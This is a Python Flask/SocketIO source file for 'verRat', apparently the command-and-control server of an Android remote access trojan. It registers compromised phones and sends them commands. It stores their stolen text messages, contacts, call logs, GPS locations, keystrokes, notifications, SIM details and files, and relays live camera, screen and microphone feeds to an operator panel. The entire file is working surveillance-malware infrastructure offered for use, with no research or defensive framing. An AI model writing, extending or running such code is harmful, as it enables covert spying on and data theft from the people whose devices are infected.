# app.py
# Module: verRat C2 Server — command dispatch, device management, live streaming
# Build: Python 3.11 / Flask 3.x / Flask-SocketIO 5.x (threading mode) / SQLite

import os
import uuid
import json
import base64
import sqlite3
import datetime
from pathlib import Path
from functools import wraps
from flask import (
    Flask, render_template, request, jsonify,
    session, redirect, url_for, send_file, abort
)
from flask_socketio import SocketIO, emit, join_room

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", "verrat_" + str(uuid.uuid4()))

# threading mode — no eventlet/gevent required; avoids Python 3.11 compat issues.
# manage_session=False is required so Flask session cookies are readable inside
# SocketIO event handlers (they share the same request context in threading mode).
socketio = SocketIO(
    app,
    cors_allowed_origins="*",
    async_mode="threading",
    manage_session=False,
)

DB_PATH    = "verrat.db"
UPLOAD_DIR = Path("uploads")
UPLOAD_DIR.mkdir(exist_ok=True)

ADMIN_USER = os.environ.get("ADMIN_USER", "admin")
ADMIN_PASS = os.environ.get("ADMIN_PASS", "verrat2024")

# runtime maps
connected_devices: dict = {}   # device_id -> info dict
device_sid_map:    dict = {}   # device_id -> socket sid
sid_device_map:    dict = {}   # socket sid -> device_id

# ─── database ─────────────────────────────────────────────────────────────────────────────

def get_db():
    conn = sqlite3.connect(DB_PATH)
    conn.row_factory = sqlite3.Row
    return conn

def init_db():
    with get_db() as db:
        db.executescript("""
            CREATE TABLE IF NOT EXISTS devices (
                id              TEXT PRIMARY KEY,
                name            TEXT,
                model           TEXT,
                android_version TEXT,
                ip              TEXT,
                battery         INTEGER DEFAULT 0,
                is_rooted       INTEGER DEFAULT 0,
                is_online       INTEGER DEFAULT 0,
                first_seen      TEXT,
                last_seen       TEXT
            );
            CREATE TABLE IF NOT EXISTS commands (
                id         INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id  TEXT,
                command    TEXT,
                args       TEXT,
                status     TEXT DEFAULT 'pending',
                created_at TEXT,
                result_at  TEXT
            );
            CREATE TABLE IF NOT EXISTS files (
                id         INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id  TEXT,
                filename   TEXT,
                size       INTEGER,
                path       TEXT,
                mime       TEXT,
                created_at TEXT
            );
            CREATE TABLE IF NOT EXISTS sms_data (
                id        INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                address   TEXT,
                body      TEXT,
                date      TEXT,
                type      TEXT
            );
            CREATE TABLE IF NOT EXISTS contacts_data (
                id        INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                name      TEXT,
                phone     TEXT,
                email     TEXT
            );
            CREATE TABLE IF NOT EXISTS calls_data (
                id        INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                number    TEXT,
                name      TEXT,
                duration  INTEGER,
                type      TEXT,
                date      TEXT
            );
            CREATE TABLE IF NOT EXISTS location_data (
                id        INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                lat       REAL,
                lng       REAL,
                accuracy  REAL,
                timestamp TEXT
            );
            CREATE TABLE IF NOT EXISTS nearby_devices (
                id          INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id   TEXT,
                type        TEXT,
                name        TEXT,
                address     TEXT,
                rssi        INTEGER,
                is_rooted   INTEGER DEFAULT 0,
                exploitable TEXT,
                timestamp   TEXT
            );
            CREATE TABLE IF NOT EXISTS keylog_data (
                id        INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                app       TEXT,
                text      TEXT,
                timestamp TEXT
            );
            CREATE TABLE IF NOT EXISTS notifications_data (
                id        INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                app       TEXT,
                title     TEXT,
                body      TEXT,
                timestamp TEXT
            );
            CREATE TABLE IF NOT EXISTS phone_data (
                id           INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id    TEXT,
                slot         INTEGER,
                carrier      TEXT,
                country      TEXT,
                number       TEXT,
                display_name TEXT,
                timestamp    TEXT
            );
            CREATE TABLE IF NOT EXISTS apps_data (
                id        INTEGER PRIMARY KEY AUTOINCREMENT,
                device_id TEXT,
                name      TEXT,
                package   TEXT,
                timestamp TEXT
            );
        """)

init_db()

# ─── auth ──────────────────────────────────────────────────────────────────────────────────

def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if not session.get("logged_in"):
            return redirect(url_for("login"))
        return f(*args, **kwargs)
    return decorated

@app.route("/login", methods=["GET", "POST"])
def login():
    error = None
    if request.method == "POST":
        if (request.form.get("user") == ADMIN_USER and
                request.form.get("pass") == ADMIN_PASS):
            session["logged_in"] = True
            return redirect(url_for("index"))
        error = "Invalid credentials"
    return render_template("login.html", error=error)

@app.route("/logout")
def logout():
    session.clear()
    return redirect(url_for("login"))

# ─── panel routes ────────────────────────────────────────────────────────────────────────

@app.route("/")
@login_required
def index():
    with get_db() as db:
        devices = db.execute(
            "SELECT * FROM devices ORDER BY last_seen DESC"
        ).fetchall()
    devices = [dict(d) for d in devices]
    for d in devices:
        d["is_online"] = d["id"] in device_sid_map
    return render_template("index.html", devices=devices,
                           online_count=len(connected_devices))

@app.route("/device/<device_id>")
@login_required
def device_detail(device_id):
    with get_db() as db:
        device = db.execute("SELECT * FROM devices WHERE id=?",
                            (device_id,)).fetchone()
        if not device:
            return redirect(url_for("index"))
        sms           = db.execute("SELECT * FROM sms_data WHERE device_id=? ORDER BY date DESC LIMIT 200",   (device_id,)).fetchall()
        contacts      = db.execute("SELECT * FROM contacts_data WHERE device_id=? LIMIT 500",                 (device_id,)).fetchall()
        calls         = db.execute("SELECT * FROM calls_data WHERE device_id=? ORDER BY date DESC LIMIT 200", (device_id,)).fetchall()
        location      = db.execute("SELECT * FROM location_data WHERE device_id=? ORDER BY timestamp DESC LIMIT 1", (device_id,)).fetchone()
        nearby        = db.execute("SELECT * FROM nearby_devices WHERE device_id=? ORDER BY timestamp DESC LIMIT 100", (device_id,)).fetchall()
        keylogs       = db.execute("SELECT * FROM keylog_data WHERE device_id=? ORDER BY timestamp DESC LIMIT 200", (device_id,)).fetchall()
        files         = db.execute("SELECT * FROM files WHERE device_id=? ORDER BY created_at DESC LIMIT 100", (device_id,)).fetchall()
        notifications = db.execute("SELECT * FROM notifications_data WHERE device_id=? ORDER BY timestamp DESC LIMIT 100", (device_id,)).fetchall()
        phone_data    = db.execute("SELECT * FROM phone_data WHERE device_id=? ORDER BY timestamp DESC LIMIT 20", (device_id,)).fetchall()
    return render_template(
        "device.html",
        device        = dict(device),
        sms           = [dict(r) for r in sms],
        contacts      = [dict(r) for r in contacts],
        calls         = [dict(r) for r in calls],
        location      = dict(location) if location else None,
        nearby        = [dict(r) for r in nearby],
        keylogs       = [dict(r) for r in keylogs],
        files         = [dict(r) for r in files],
        notifications = [dict(r) for r in notifications],
        phone_data    = [dict(r) for r in phone_data],
        is_online     = device_id in device_sid_map
    )

@app.route("/download/<int:file_id>")
@login_required
def download_file(file_id):
    with get_db() as db:
        f = db.execute("SELECT * FROM files WHERE id=?", (file_id,)).fetchone()
    if not f:
        abort(404)
    return send_file(f["path"], as_attachment=True, download_name=f["filename"])

# ─── API ───────────────────────────────────────────────────────────────────────────────────

@app.route("/api/devices")
@login_required
def api_devices():
    with get_db() as db:
        rows = db.execute("SELECT * FROM devices ORDER BY last_seen DESC").fetchall()
    result = [dict(r) for r in rows]
    for d in result:
        d["is_online"] = d["id"] in device_sid_map
    return jsonify(result)

@app.route("/api/send_command", methods=["POST"])
@login_required
def send_command():
    data      = request.json
    device_id = data.get("device_id")
    command   = data.get("command")
    args      = data.get("args", {})
    if device_id not in device_sid_map:
        return jsonify({"status": "error", "msg": "Device offline"})
    sid = device_sid_map[device_id]
    now = datetime.datetime.utcnow().isoformat()
    with get_db() as db:
        db.execute(
            "INSERT INTO commands (device_id,command,args,status,created_at) VALUES (?,?,?,?,?)",
            (device_id, command, json.dumps(args), "sent", now)
        )
    socketio.emit("command", {"cmd": command, "args": args}, to=sid)
    return jsonify({"status": "ok"})

@app.route("/api/location_history/<device_id>")
@login_required
def location_history(device_id):
    with get_db() as db:
        rows = db.execute(
            "SELECT * FROM location_data WHERE device_id=? ORDER BY timestamp DESC LIMIT 100",
            (device_id,)
        ).fetchall()
    return jsonify([dict(r) for r in rows])

@app.route("/api/nearby/<device_id>")
@login_required
def api_nearby(device_id):
    with get_db() as db:
        rows = db.execute(
            "SELECT * FROM nearby_devices WHERE device_id=? ORDER BY timestamp DESC LIMIT 100",
            (device_id,)
        ).fetchall()
    return jsonify([dict(r) for r in rows])

# ─── SocketIO — device side ───────────────────────────────────────────────────────────────

@socketio.on("connect")
def on_connect():
    pass  # devices connect anonymously; identity established via 'register'

@socketio.on("disconnect")
def on_disconnect():
    sid = request.sid
    device_id = sid_device_map.pop(sid, None)
    if device_id:
        device_sid_map.pop(device_id, None)
        connected_devices.pop(device_id, None)
        with get_db() as db:
            db.execute("UPDATE devices SET is_online=0 WHERE id=?", (device_id,))
        socketio.emit("device_offline", {"id": device_id}, namespace="/panel")

@socketio.on("register")
def on_register(data):
    device_id = data.get("id") or str(uuid.uuid4())
    sid       = request.sid
    device_sid_map[device_id] = sid
    sid_device_map[sid]        = device_id
    connected_devices[device_id] = data
    now = datetime.datetime.utcnow().isoformat()
    with get_db() as db:
        exists = db.execute("SELECT id FROM devices WHERE id=?", (device_id,)).fetchone()
        if exists:
            db.execute(
                """UPDATE devices SET name=?,model=?,android_version=?,ip=?,
                   battery=?,is_rooted=?,is_online=1,last_seen=? WHERE id=?""",
                (data.get("name"), data.get("model"), data.get("android_version"),
                 request.remote_addr, data.get("battery", 0),
                 int(data.get("is_rooted", False)), now, device_id)
            )
        else:
            db.execute(
                """INSERT INTO devices
                   (id,name,model,android_version,ip,battery,is_rooted,is_online,first_seen,last_seen)
                   VALUES (?,?,?,?,?,?,?,1,?,?)""",
                (device_id, data.get("name"), data.get("model"),
                 data.get("android_version"), request.remote_addr,
                 data.get("battery", 0), int(data.get("is_rooted", False)), now, now)
            )
    join_room(device_id)
    emit("registered", {"id": device_id})
    socketio.emit("device_online",
                  dict(data, id=device_id, ip=request.remote_addr),
                  namespace="/panel")

@socketio.on("data")
def on_data(payload):
    sid       = request.sid
    device_id = sid_device_map.get(sid)
    if not device_id:
        return
    dtype   = payload.get("type")
    content = payload.get("data")
    now     = datetime.datetime.utcnow().isoformat()
    with get_db() as db:
        if dtype == "sms":
            for m in content:
                db.execute(
                    "INSERT INTO sms_data (device_id,address,body,date,type) VALUES (?,?,?,?,?)",
                    (device_id, m.get("address"), m.get("body"), m.get("date"), m.get("type"))
                )
        elif dtype == "contacts":
            for c in content:
                db.execute(
                    "INSERT INTO contacts_data (device_id,name,phone,email) VALUES (?,?,?,?)",
                    (device_id, c.get("name"), c.get("phone"), c.get("email"))
                )
        elif dtype == "calls":
            for c in content:
                db.execute(
                    "INSERT INTO calls_data (device_id,number,name,duration,type,date) VALUES (?,?,?,?,?,?)",
                    (device_id, c.get("number"), c.get("name"),
                     c.get("duration"), c.get("type"), c.get("date"))
                )
        elif dtype == "location":
            db.execute(
                "INSERT INTO location_data (device_id,lat,lng,accuracy,timestamp) VALUES (?,?,?,?,?)",
                (device_id, content.get("lat"), content.get("lng"),
                 content.get("accuracy"), now)
            )
        elif dtype == "nearby":
            for d in content:
                db.execute(
                    """INSERT INTO nearby_devices
                       (device_id,type,name,address,rssi,is_rooted,exploitable,timestamp)
                       VALUES (?,?,?,?,?,?,?,?)""",
                    (device_id, d.get("type"), d.get("name"), d.get("address"),
                     d.get("rssi"), int(d.get("is_rooted", False)),
                     d.get("exploitable"), now)
                )
        elif dtype == "keylog":
            for k in content:
                db.execute(
                    "INSERT INTO keylog_data (device_id,app,text,timestamp) VALUES (?,?,?,?)",
                    (device_id, k.get("app"), k.get("text"), k.get("timestamp", now))
                )
        elif dtype == "notification":
            for n in content:
                db.execute(
                    "INSERT INTO notifications_data (device_id,app,title,body,timestamp) VALUES (?,?,?,?,?)",
                    (device_id, n.get("app"), n.get("title"), n.get("body"), n.get("timestamp", now))
                )
        elif dtype == "phone_data":
            # correctly stores SIM / carrier data from PhoneDataModule
            for p in content:
                db.execute(
                    """INSERT INTO phone_data
                       (device_id,slot,carrier,country,number,display_name,timestamp)
                       VALUES (?,?,?,?,?,?,?)""",
                    (device_id,
                     p.get("slot", 0),
                     p.get("carrier", ""),
                     p.get("country", ""),
                     p.get("number", ""),
                     p.get("display_name", ""),
                     now)
                )
        elif dtype == "apps":
            for a in content:
                db.execute(
                    "INSERT INTO apps_data (device_id,name,package,timestamp) VALUES (?,?,?,?)",
                    (device_id, a.get("name"), a.get("package"), now)
                )
        elif dtype == "file":
            filename  = content.get("name", "unknown")
            file_data = base64.b64decode(content.get("data", ""))
            dest_dir  = UPLOAD_DIR / device_id
            dest_dir.mkdir(parents=True, exist_ok=True)
            dest_path = dest_dir / filename
            dest_path.write_bytes(file_data)
            db.execute(
                "INSERT INTO files (device_id,filename,size,path,mime,created_at) VALUES (?,?,?,?,?,?)",
                (device_id, filename, len(file_data), str(dest_path), content.get("mime", ""), now)
            )
    # forward live data to panel namespace
    socketio.emit("live_data",
                  {"device_id": device_id, "type": dtype, "data": content},
                  namespace="/panel")

@socketio.on("camera_frame")
def on_camera_frame(data):
    device_id = sid_device_map.get(request.sid)
    if device_id:
        socketio.emit("camera_frame",
                      {"device_id": device_id, "frame": data.get("frame")},
                      namespace="/panel")

@socketio.on("screen_frame")
def on_screen_frame(data):
    device_id = sid_device_map.get(request.sid)
    if device_id:
        socketio.emit("screen_frame",
                      {"device_id": device_id, "frame": data.get("frame")},
                      namespace="/panel")

@socketio.on("mic_chunk")
def on_mic_chunk(data):
    device_id = sid_device_map.get(request.sid)
    if device_id:
        socketio.emit("mic_chunk",
                      {"device_id": device_id, "chunk": data.get("chunk")},
                      namespace="/panel")

# ─── panel namespace (browser side) ────────────────────────────────────────────────────

@socketio.on("connect", namespace="/panel")
def panel_connect():
    # manage_session=False means we can read the Flask session directly here.
    # Reject any browser that hasn't logged in via /login.
    if not session.get("logged_in"):
        return False

# ─── entry point ────────────────────────────────────────────────────────────────────────────

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    socketio.run(app, host="0.0.0.0", port=port, debug=False)
